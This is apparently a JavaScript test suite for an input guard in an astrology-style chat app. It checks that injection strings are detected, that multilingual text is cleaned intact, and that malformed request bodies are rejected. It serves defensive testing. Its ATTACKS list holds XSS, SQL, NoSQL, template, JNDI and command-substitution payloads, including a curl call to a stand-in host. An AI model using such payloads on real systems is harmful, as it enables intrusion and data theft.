import test from "node:test";
import assert from "node:assert/strict";
import crypto from "node:crypto";
import request from "supertest";
import { createApp } from "../app.js";
import { clean, isCode, tooHeavy } from "../brain/guard.js";
import { collection } from "../db.js";
import { LIMITS } from "../engine/index.js";
import { inspect } from "../input.js";
import { _reset, strike } from "../shield.js";

const app = createApp(), TZ = "Asia/Kolkata";
test.beforeEach(() => _reset());
async function guest() {
  const { body } = await request(app).post("/api/guest").send({ accepted: true, tz: TZ }).expect(201), auth = (r) => r.set("Authorization", `Bearer ${body.token}`);
  const p = (await auth(request(app).post("/api/people")).send({ fullName: "Meera Raghunathan", dob: "1994-10-16", tradition: "indian", isSelf: true, tz: TZ }).expect(201)).body.person;
  return { auth, p, say: (text) => auth(request(app).post("/api/chat")).send({ personId: p.id, text, clientId: crypto.randomUUID(), tz: TZ }) };
}
const ATTACKS = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "< svg/onload=alert(1)>", "\uFF1Cscript\uFF1Ealert(1)", "javascript:alert(1)", "x'; DROP TABLE users; --", "' OR '1'='1", "1 UNION SELECT password FROM users", "{{7*7}}", "${jndi:ldap://x/a}", "<%= system('id') %>", '{"$gt":""}', "'; delete from people", "require('child_process')", "$(curl evil.test)"];

test("code is recognised, and ordinary words are not mistaken for it", () => {
  for (const s of ATTACKS) assert.ok(isCode(s), s);
  for (const s of ["I <3 him, 5 < 7 and 9 > 2", "Should I drop out of college; my table is a mess?", "I want to select a union bank branch", "She said 'yes' or 'no', 1 or 2", "Is $500 enough? Where do I go", "Once = never again", "मुझे क्या करना चाहिए?", "Execute the plan (system test) in March", "O'Brien and D'Souza", "Rs. 1,20,000/- & 5% off {maybe}"]) assert.ok(!isCode(s), s);
});
test("text is cleaned without harming any language", () => {
  assert.equal(clean("a<b>bold</b> <script>x</script> c"), "a bold   x  c"); assert.equal(clean("I <3 you"), "I <3 you"); assert.equal(clean("safe\u202Eevil\u200B"), "safeevil");
  assert.equal(clean("a".repeat(500)).length, 8); assert.equal(clean("noooo way!!!"), "noooo way!!!"); assert.equal(clean("9820011223"), "9820011223");
  assert.ok(clean(`Z${"\u0301".repeat(400)}`).length <= 5);
  for (const s of ["क्षत्रियों की स्थिति", "শ্রীকান্ত", "ஸ்ரீநிவாஸன்", "శ్రీనివాస్", "ಶ್ರೀನಿವಾಸ್", "Ça va, señor?"]) assert.equal(clean(s), s.normalize("NFKC"));
  assert.ok(!tooHeavy("क".repeat(LIMITS.message))); assert.ok(tooHeavy("\u{1F600} ".repeat(300))); assert.ok(!tooHeavy("so happy \u{1F600}\u{1F389} \u20B95,000!"));
  assert.equal([...clean("\u{1F600}".repeat(900))].length, 6); assert.equal(clean("\u{1F468}\u200D\u{1F469}\u200D\u{1F467} family"), "\u{1F468}\u200D\u{1F469}\u200D\u{1F467} family");
});
test("bodies built to confuse or overload the server are turned away", async () => {
  assert.equal(inspect({ a: { $gt: "" } }), "shape"); assert.equal(inspect(JSON.parse('{"__proto__":{"admin":true}}')), "shape"); assert.equal(inspect({ a: { b: { c: { d: { e: 1 } } } } }), "shape");
  assert.equal(inspect({ list: Array(500).fill(1) }), "shape"); assert.equal(inspect({ password: "<script>x</script>1234" }), "ok"); assert.equal(inspect({ text: "hello", tz: TZ }), "ok");
  const g = await guest();
  for (const body of [{ personId: { $ne: null }, text: "hi" }, { text: { $gt: "" } }]) await g.auth(request(app).post("/api/chat")).send(body).expect(400);
  await g.auth(request(app).post("/api/chat")).set("Content-Type", "application/json").send(`{"text":"${"a".repeat(40_000)}"}`).expect(400);
  for (const id of ["1", "..%2f..%2fetc", "x' or 1=1", "a".repeat(5000)]) assert.ok([400, 404].includes((await g.auth(request(app).get(`/api/people/${encodeURIComponent(id)}/thread`))).status));
});
test("every box refuses text that is too long, or code", async () => {
  const g = await guest(), over = (n) => "word ".repeat(n / 5 + 1);
  await g.say(over(LIMITS.message)).expect(422); await g.say("\u{1F600} ".repeat(400)).expect(422);
  const forms = [["patch", `/api/people/${g.p.id}`, "fullName", LIMITS.name], ["patch", `/api/people/${g.p.id}`, "work", LIMITS.work], ["patch", `/api/people/${g.p.id}`, "note", LIMITS.about], ["patch", `/api/people/${g.p.id}`, "place", LIMITS.place], ["post", "/api/feedback", "note", LIMITS.feedback], ["post", "/api/issues", "message", LIMITS.issue], ["patch", `/api/memories/${crypto.randomUUID()}`, "text", LIMITS.memory]];
  for (const [method, path, field, max] of forms) {
    await g.auth(request(app)[method](path)).send({ value: 1, [field]: over(max) }).expect(422);
    const r = await g.auth(request(app)[method](path)).send({ value: 1, [field]: ATTACKS[0] }).expect(422); assert.match(r.body.error, /plain words/);
  }
  assert.equal((await g.auth(request(app).get("/api/me"))).body.people[0].fullName, "Meera Raghunathan");
});
test("code in the chat is answered without the AI, and shows up under Security", async () => {
  const g = await guest(), r = await g.say(`${ATTACKS[0]} hello`).expect(200);
  assert.match(r.text, /rather talk about you/); assert.ok(!r.text.includes("Mulank"));
  const danger = await g.say(`<b onclick=x> I want to kill myself`).expect(200); assert.match(danger.text, /14416/);
  strike("203.0.113.77", "code", { path: "/x" });
  assert.ok(!JSON.stringify(await collection("messages").find()).includes("<script>"));
});
